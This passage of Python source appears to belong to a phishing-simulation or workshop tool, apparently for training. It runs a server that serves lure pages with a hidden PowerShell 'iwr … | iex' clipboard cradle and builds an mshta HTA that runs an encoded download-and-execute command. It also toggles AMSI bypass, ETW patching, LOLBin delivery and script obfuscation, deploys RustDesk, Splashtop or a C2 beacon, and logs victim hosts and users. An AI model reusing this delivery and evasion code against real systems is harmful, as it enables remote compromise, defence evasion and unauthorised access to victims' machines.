            "Beacon 'cloudflared-shell-launch'\n"
            'Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ShellPath`"" -WindowStyle Hidden',
            "$env:_SHELL_HTML = $HtmlContent\n"
            "Beacon 'cloudflared-shell-launch'\n"
            "$ShellBytes = [Text.Encoding]::Unicode.GetBytes($ShellContent)\n"
            "$ShellEnc = [Convert]::ToBase64String($ShellBytes)\n"
            'Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $ShellEnc" -WindowStyle Hidden',
        )

    return text


_STAGE0_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage0\.ps1)""")
_STAGE1_HTA_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage1\.hta)""")
_LOADER_JS_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/loader\.js)""")
_RUN_CMD_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/run\.cmd)""")
_ENC_PAYLOAD_RE = re.compile(r'-e(?:nc)?\s+([A-Za-z0-9+/=]+)')


def _current_stage1_url(cradle_text):
    """Extract the stage1 URL from a cradle line (ps1, stage0, hta, or -enc form)."""
    m = _STAGE1_URL_RE.search(cradle_text)
    if m:
        return m.group(1)
    m = _STAGE0_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('stage0.ps1', 'stage1.ps1')
    m = _STAGE1_HTA_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('stage1.hta', 'stage1.ps1')
    m = _LOADER_JS_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('loader.js', 'stage1.ps1')
    m = _RUN_CMD_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('run.cmd', 'stage1.ps1')
    m = _ENC_PAYLOAD_RE.search(cradle_text)
    if m:
        try:
            decoded = base64.b64decode(m.group(1)).decode('utf-16-le')
            url_m = _STAGE1_URL_RE.search(decoded)
            if url_m:
                return url_m.group(1)
            url_m = _STAGE0_URL_RE.search(decoded)
            if url_m:
                return url_m.group(1).replace('stage0.ps1', 'stage1.ps1')
        except Exception:
            pass
    return None


def _write_stage1_hta(url, needs_stage0):
    """Serve stage1.hta: a VBScript wrapper that runs the PowerShell cradle via mshta.

    Uses -EncodedCommand so the pipe in ``iwr … | iex`` is not
    interpreted by cmd.exe when WScript.Shell.Run invokes PowerShell.
    """
    if needs_stage0:
        download_url = url.replace('stage1.ps1', 'stage0.ps1')
    else:
        download_url = url
    cmd = f'iwr {download_url} -useb | iex'
    enc = base64.b64encode(cmd.encode('utf-16-le')).decode()
    hta = (
        '<html>\n<head>\n'
        '<HTA:APPLICATION ID="ttx" SHOWINTASKBAR="no" WINDOWSTATE="minimize" />\n'
        '</head>\n<body>\n'
        '<script language="VBScript">\n'
        f'CreateObject("WScript.Shell").Run "powershell -w hidden -enc {enc}", 0, False\n'
        'window.close()\n'
        '</script>\n</body>\n</html>\n'
    )
    (ROOT / 'stage1.hta').write_text(hta)


def _remove_stage1_hta():
    """Remove the served stage1.hta when the LOLBin cradle is off."""
    hta = ROOT / 'stage1.hta'
    if hta.exists():
        hta.unlink()


def switch_lure(template_id):
    """Switch the served lure page to a different template.

    Copies the template HTML to ttx/index.html and re-applies all
    transforms so the clipboard cradle and attack mode stay correct.

    Returns (success: bool, message: str).
    """
    global _lure_template
    if template_id not in LURE_TEMPLATES:
        return False, f'Unknown template "{template_id}". Available: {", ".join(sorted(LURE_TEMPLATES))}'
    meta = LURE_TEMPLATES[template_id]
    src = LURES / meta['file']
    if not src.exists():
        return False, f'Template file missing: {meta["file"]}'
    index = ROOT / 'index.html'
    old_url = None
    if index.exists():
        m = _CRADLE_RE.search(index.read_text())
        if m:
            old_url = _current_stage1_url(m.group())
    src_html = src.read_text()
    if old_url:
        m = _CRADLE_RE.search(src_html)
        if m:
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {old_url} -useb | iex"`;'
            )
            src_html = src_html[:m.start()] + new_line + src_html[m.end():]
    index.write_text(src_html)
    _lure_template = template_id
    _apply_all_transforms()
    return True, f'Switched to {meta["name"]}'


def _apply_all_transforms():
    """Apply current evasion + weaponization + difficulty to all served .ps1 files and the clipboard cradle."""
    # Defender mode (TermFix) is incompatible with AMSI bypass, ETW patch,
    # and LOLBin.  AMSI scans -EncodedCommand content before execution, so
    # reflection-based patches (amsiInitFailed, PSEtwLogProvider) trigger
    # PsAttack.B before they can take effect.
    if _weapon_flags['defender']:
        _evasion_flags['amsi'] = False
        _evasion_flags['etw'] = False
        _weapon_flags['lolbin'] = False
    transforms_active = (
        any(_evasion_flags.values())
        or any(_weapon_flags.values())
        or _difficulty != 'normal'
    )
    if not transforms_active:
        _revert_hard_mode()
        _apply_cradle_evasion()
        return
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        source = orig.read_text()
        source = _fileless_cloudflared_transform(source, ps1)
        source = _weapon_body_transforms(source)
        source = _evasion_body_transforms(source)
        header = _weapon_header() + _evasion_header()
        source = _insert_header(source, header)
        if _difficulty == 'hard':
            source = _strip_ps1_comments(source)
        elif _difficulty == 'extra-hard':
            source = _obfuscate_ps1(source)
        ps1.write_text(source)
    _apply_cradle_evasion()


def _clear_orig_files():
    """Remove stale .orig backups after a tool switch regenerates files."""
    for orig in ROOT.glob('**/*.ps1.orig'):
        orig.unlink()


def parse_event(line):
    match = REQUEST.search(line)
    if not match:
        return None
    when, target, _status = match.groups()
    url = urlsplit(target)
    if url.path != '/beacon':
        return None
    fields = parse_qs(url.query, keep_blank_values=True)
    stage = fields.get('s', [''])[0]
    if not stage:
        return None
    try:
        timestamp = datetime.strptime(when, '%d/%b/%Y:%H:%M:%S %z').isoformat()
    except ValueError:
        timestamp = when
    return {
        'time': timestamp,
        'stage': stage,
        'host': fields.get('h', [''])[0],
        'user': fields.get('u', [''])[0],
    }


def events():
    if not ACCESS_LOG.exists():
        return []
    # Bound memory for long workshops; the export contains the most recent 5000.
    from collections import deque
    with ACCESS_LOG.open(errors='replace') as log:
        lines = deque(log, maxlen=10000)
    return [event for line in lines if (event := parse_event(line))][-5000:]


def _parse_manifest(path):
    """Read a tool manifest file and return its fields as a dict."""
    fields = {}
    for line in path.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        key, _, value = line.partition('=')
        fields[key.strip()] = value.strip().strip('"')
    return fields


def available_tools():
    """Discover every RMM module from rmm/*/manifest under ROOT."""
    tools = []
    rmm_dir = ROOT / 'rmm'
    if not rmm_dir.is_dir():
        return tools
    for manifest in sorted(rmm_dir.glob('*/manifest')):
        fields = _parse_manifest(manifest)
        tool_id = fields.get('TOOL_ID', '')
        if not tool_id:
            continue
        payload_file = fields.get('PAYLOAD_FILE', '')
        payload_present = bool(
            payload_file and (rmm_dir / tool_id / payload_file).is_file()
        )
        tools.append({
            'id': tool_id,
            'name': fields.get('DISPLAY_NAME', tool_id),
            'payload_file': payload_file,
            'payload_present': payload_present,
            'readme': fields.get('README', ''),
        })
    return tools


def status():
    active = (ROOT / '.active-rmm')
    current = (ROOT / '.current-url')
    tool = active.read_text().strip() if active.exists() else 'Starting'
    url = current.read_text().strip() + '/ttx/' if current.exists() else ''
    tool_id = tool.split(' ', 1)[0]
    manifest = ROOT / 'rmm' / tool_id / 'manifest'
    payload = ''
    if manifest.exists():
        for line in manifest.read_text().splitlines():
            if line.startswith('PAYLOAD_FILE='):
                payload = line.partition('=')[2].strip('"')
                break
    ready = bool(payload and (ROOT / 'rmm' / tool_id / payload).is_file())
    return {'tool': tool, 'tool_id': tool_id, 'url': url, 'payload_ready': ready}


def credentials():
    """Return the connection credentials for the active tool from env vars."""
    st = status()
    tool_id = st.get('tool_id', '')
    creds = {'tool_id': tool_id, 'fields': []}
    if tool_id == 'rustdesk':
        creds['fields'].append({
            'label': 'Unattended password',
            'value': os.getenv('RUSTDESK_PASSWORD', ''),
        })
    elif tool_id == 'splashtop':
        creds['fields'].append({
            'label': 'Deployment code',
            'value': os.getenv('SPLASHTOP_DCODE', ''),
        })
    elif tool_id == 'simplebeacon':
        creds['fields'].append({
            'label': 'C2 server',
            'value': os.getenv('BEACONATOR_SERVER', ''),
        })
        creds['fields'].append({
            'label': 'C2 port',
            'value': os.getenv('BEACONATOR_PORT', '5074'),
        })
    return creds


# ── Editable config variables ──────────────────────────────────────────────
# Each entry maps an env-var name to a human label and which tool it belongs to.
_CONFIG_VARS = [
    {'env': 'RUSTDESK_PASSWORD',    'label': 'RustDesk password',       'tool': 'rustdesk'},
    {'env': 'SPLASHTOP_DCODE',      'label': 'Splashtop deploy code',   'tool': 'splashtop'},
    {'env': 'BEACONATOR_SERVER',    'label': 'Beaconator C2 server',    'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_PORT',      'label': 'Beaconator C2 port',      'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_ENCODING',  'label': 'Beaconator encoding',     'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_INTERVAL',  'label': 'Beaconator interval (s)', 'tool': 'simplebeacon'},
]


def get_config():
    """Return all editable config variables with current values."""
    return [
        {'env': v['env'], 'label': v['label'], 'tool': v['tool'],
         'value': os.getenv(v['env'], '')}
        for v in _CONFIG_VARS
    ]


def set_config(changes):
    """Apply config changes: update env vars and rebake served scripts.

    *changes* is a dict of env-var-name → new-value.
    Returns (success: bool, message: str).
    """
    allowed = {v['env'] for v in _CONFIG_VARS}
    bad = set(changes) - allowed
    if bad:
        return False, f'Unknown config keys: {", ".join(sorted(bad))}'

    for key, value in changes.items():
        os.environ[key] = str(value)

    # Rebake served scripts from source with updated env
    st = status()
    tool_id = st.get('tool_id', 'splashtop')
    with _switch_lock:
        try:
            env = {**os.environ, 'RMM_TOOL': tool_id}
            subprocess.run(
                ['python3', str(Path(__file__).with_name('prepare.py'))],
                env=env, check=True, capture_output=True, text=True,
            )
            select_script = ROOT / 'select-rmm.sh'
            subprocess.run(
                ['bash', str(select_script), tool_id],
                check=True, capture_output=True, text=True,
            )
            current_url_file = ROOT / '.current-url'
            if current_url_file.exists():
                url = current_url_file.read_text().strip()
                set_url_script = ROOT / 'set-url.sh'
                subprocess.run(
                    ['bash', str(set_url_script), url],
                    check=True, capture_output=True, text=True,
                )
            _clear_orig_files()
            if _difficulty != 'normal' or any(_evasion_flags.values()) or any(_weapon_flags.values()):
                _apply_all_transforms()
            return True, 'Configuration updated and scripts rebaked'
        except subprocess.CalledProcessError as exc:
            detail = (exc.stderr or exc.stdout or str(exc)).strip()
            return False, f'Rebake failed: {detail}'


def switch_tool(new_tool_id):
    """Switch the active RMM module at runtime.

    Re-runs prepare.py to get a fresh copy from the read-only source,
    then select-rmm.sh + set-url.sh so the served files are correct.

    Returns (success: bool, message: str).
    """
    # Validate against available manifests
    known_ids = {t['id'] for t in available_tools()}
    if new_tool_id not in known_ids:
        return False, f'Unknown tool "{new_tool_id}". Available: {", ".join(sorted(known_ids))}'

    with _switch_lock:
        try:
            # 1. Re-run prepare.py with the new tool
            env = {**os.environ, 'RMM_TOOL': new_tool_id}
            subprocess.run(
                ['python3', str(Path(__file__).with_name('prepare.py'))],
                env=env, check=True, capture_output=True, text=True,
            )

            # 2. Re-run select-rmm.sh to inject the tool id into rmm.ps1
            select_script = ROOT / 'select-rmm.sh'
            subprocess.run(
                ['bash', str(select_script), new_tool_id],
                check=True, capture_output=True, text=True,
            )

            # 3. Re-run set-url.sh to rewrite URLs in the new tool's files
            current_url_file = ROOT / '.current-url'
            if current_url_file.exists():
                url = current_url_file.read_text().strip()
                set_url_script = ROOT / 'set-url.sh'
                subprocess.run(
                    ['bash', str(set_url_script), url],
                    check=True, capture_output=True, text=True,
                )

            # Re-apply transforms to the freshly generated files
            _clear_orig_files()
            if _difficulty != 'normal' or any(_evasion_flags.values()) or any(_weapon_flags.values()):
                _apply_all_transforms()

            return True, f'Switched to {new_tool_id}'
        except subprocess.CalledProcessError as exc:
            detail = (exc.stderr or exc.stdout or str(exc)).strip()
            return False, f'Switch failed: {detail}'


class Handler(BaseHTTPRequestHandler):
    def send(self, content, content_type, filename=None):
        self.send_response(200)
        self.send_header('Content-Type', content_type)
        self.send_header('Content-Length', str(len(content)))
        self.send_header('Cache-Control', 'no-store')
        self.send_header('X-Content-Type-Options', 'nosniff')
        # Allow the in-page facilitator console (served via tunnel) to reach this API
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        if content_type.startswith('text/html'):
            self.send_header('Content-Security-Policy', "default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline'")
        if filename:
            self.send_header('Content-Disposition', f'attachment; filename="{filename}"')
        self.end_headers()
        self.wfile.write(content)

    def do_OPTIONS(self):
        """Handle CORS preflight for the in-page facilitator console."""
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.send_header('Content-Length', '0')
        self.end_headers()

    def do_GET(self):
        route = urlsplit(self.path).path
        if route == '/':
            self.send(PAGE.read_bytes(), 'text/html; charset=utf-8')
        elif route == '/theme.css':
            self.send(THEME.read_bytes(), 'text/css; charset=utf-8')
        elif route == '/mascot.png':
            self.send(MASCOT.read_bytes(), 'image/png')
        elif route == '/favicon.png':
            self.send(FAVICON.read_bytes(), 'image/png')
        elif route == '/api/status':
            self.send(json.dumps(status()).encode(), 'application/json')
        elif route == '/api/events':
            self.send(json.dumps(events()).encode(), 'application/json')
        elif route == '/api/tools':
            self.send(json.dumps(available_tools()).encode(), 'application/json')
        elif route == '/api/credentials':
            self.send(json.dumps(credentials()).encode(), 'application/json')
        elif route == '/api/difficulty':
            self.send(json.dumps({'mode': _difficulty}).encode(), 'application/json')
        elif route == '/api/evasion':
            self.send(json.dumps({
                'level': _evasion_level(),
                'flags': dict(_evasion_flags),
                'launch': _current_launch_diagnostics(),
            }).encode(), 'application/json')
        elif route == '/api/weaponization':
            self.send(json.dumps({
                'flags': dict(_weapon_flags),
                'launch': _current_launch_diagnostics(),
            }).encode(), 'application/json')
        elif route == '/api/lure':
            templates = []
            for tid, meta in LURE_TEMPLATES.items():
                templates.append({
                    'id': tid,
                    'name': meta['name'],
                    'description': meta['description'],
                    'active': tid == _lure_template,
                })
            self.send(json.dumps({
                'active': _lure_template,
                'templates': templates,
            }).encode(), 'application/json')
        elif route == '/api/config':
            self.send(json.dumps(get_config()).encode(), 'application/json')
        elif route == '/api/export.csv':
            output = StringIO()
            writer = csv.DictWriter(output, fieldnames=['time', 'host', 'user', 'stage'])
            writer.writeheader()
            writer.writerows(events())
            self.send(output.getvalue().encode(), 'text/csv; charset=utf-8', 'ttx-events.csv')
        else:
            self.send_error(404)

    def do_POST(self):
        route = urlsplit(self.path).path
        if route == '/api/switch-rmm':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            tool_id = data.get('tool', '').strip()
            if not tool_id:
                self.send(json.dumps({'ok': False, 'error': 'Missing "tool" field'}).encode(), 'application/json')
                return
            ok, message = switch_tool(tool_id)
            self.send(json.dumps({'ok': ok, 'error': '' if ok else message, 'message': message}).encode(), 'application/json')
        elif route == '/api/config':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            if not isinstance(data, dict):
                self.send(json.dumps({'ok': False, 'error': 'Expected object of env-var changes'}).encode(), 'application/json')
                return
            ok, message = set_config(data)
            self.send(json.dumps({'ok': ok, 'error': '' if ok else message, 'message': message}).encode(), 'application/json')
        elif route == '/api/lure':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            template_id = data.get('template', '').strip()
            if not template_id:
                self.send(json.dumps({'ok': False, 'error': 'Missing "template" field'}).encode(), 'application/json')
                return
            with _switch_lock:
                ok, message = switch_lure(template_id)
            self.send(json.dumps({
                'ok': ok,
                'error': '' if ok else message,
                'message': message,
                'active': _lure_template,
            }).encode(), 'application/json')
        elif route == '/api/events/clear':
            try:
                ACCESS_LOG.write_text('')
            except OSError as exc:
                self.send(json.dumps({'ok': False, 'error': str(exc)}).encode(), 'application/json')
                return
            self.send(json.dumps({'ok': True}).encode(), 'application/json')
        elif route == '/api/difficulty':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            mode = data.get('mode', 'normal')
            if mode not in ('normal', 'hard', 'extra-hard'):
                self.send(json.dumps({'ok': False, 'error': f'Unknown mode "{mode}"'}).encode(), 'application/json')
                return
            global _difficulty
            if mode != _difficulty:
                _difficulty = mode
                _apply_all_transforms()
            self.send(json.dumps({'ok': True, 'mode': _difficulty}).encode(), 'application/json')
        elif route == '/api/evasion':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            global _evasion_flags
            if 'flags' in data:
                flags = data['flags']
                if not isinstance(flags, dict):
                    self.send(json.dumps({'ok': False, 'error': 'flags must be an object'}).encode(), 'application/json')
                    return
                bad = set(flags) - set(_evasion_flags)
                if bad:
                    self.send(json.dumps({'ok': False, 'error': f'Unknown flags: {", ".join(sorted(bad))}'}).encode(), 'application/json')
                    return
                new_flags = dict(_evasion_flags)
                for k, v in flags.items():
                    new_flags[k] = bool(v)
                if new_flags != _evasion_flags:
                    _evasion_flags = new_flags
                    _apply_all_transforms()
            elif 'level' in data:
                level = data['level']
                presets = {
                    'off': {'amsi': False, 'etw': False, 'cradle': False, 'strings': False},
                    'standard': {'amsi': True, 'etw': False, 'cradle': False, 'strings': False},
                    'full': {'amsi': True, 'etw': True, 'cradle': True, 'strings': True},
                }
                if level not in presets:
                    self.send(json.dumps({'ok': False, 'error': f'Unknown level "{level}"'}).encode(), 'application/json')
                    return
                new_flags = presets[level]
                if new_flags != _evasion_flags:
                    _evasion_flags = new_flags
                    _apply_all_transforms()
            self.send(json.dumps({
                'ok': True,
                'level': _evasion_level(),
                'flags': dict(_evasion_flags),
                'launch': _current_launch_diagnostics(),
            }).encode(), 'application/json')
        elif route == '/api/weaponization':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            global _weapon_flags
            if 'flags' not in data or not isinstance(data['flags'], dict):
                self.send(json.dumps({'ok': False, 'error': 'flags must be an object'}).encode(), 'application/json')
                return
            flags = data['flags']
            bad = set(flags) - set(_weapon_flags)
            if bad:
                self.send(json.dumps({'ok': False, 'error': f'Unknown flags: {", ".join(sorted(bad))}'}).encode(), 'application/json')
                return
            new_flags = dict(_weapon_flags)
            for k, v in flags.items():
                new_flags[k] = bool(v)
            if new_flags != _weapon_flags:
                _weapon_flags = new_flags
                _apply_all_transforms()
            self.send(json.dumps({
                'ok': True,
                'flags': dict(_weapon_flags),
                'launch': _current_launch_diagnostics(),
            }).encode(), 'application/json')
        else:
            self.send_error(404)


def main():
    server = ThreadingHTTPServer(('0.0.0.0', 3000), Handler)
    server.serve_forever()


if __name__ == '__main__':
    main()
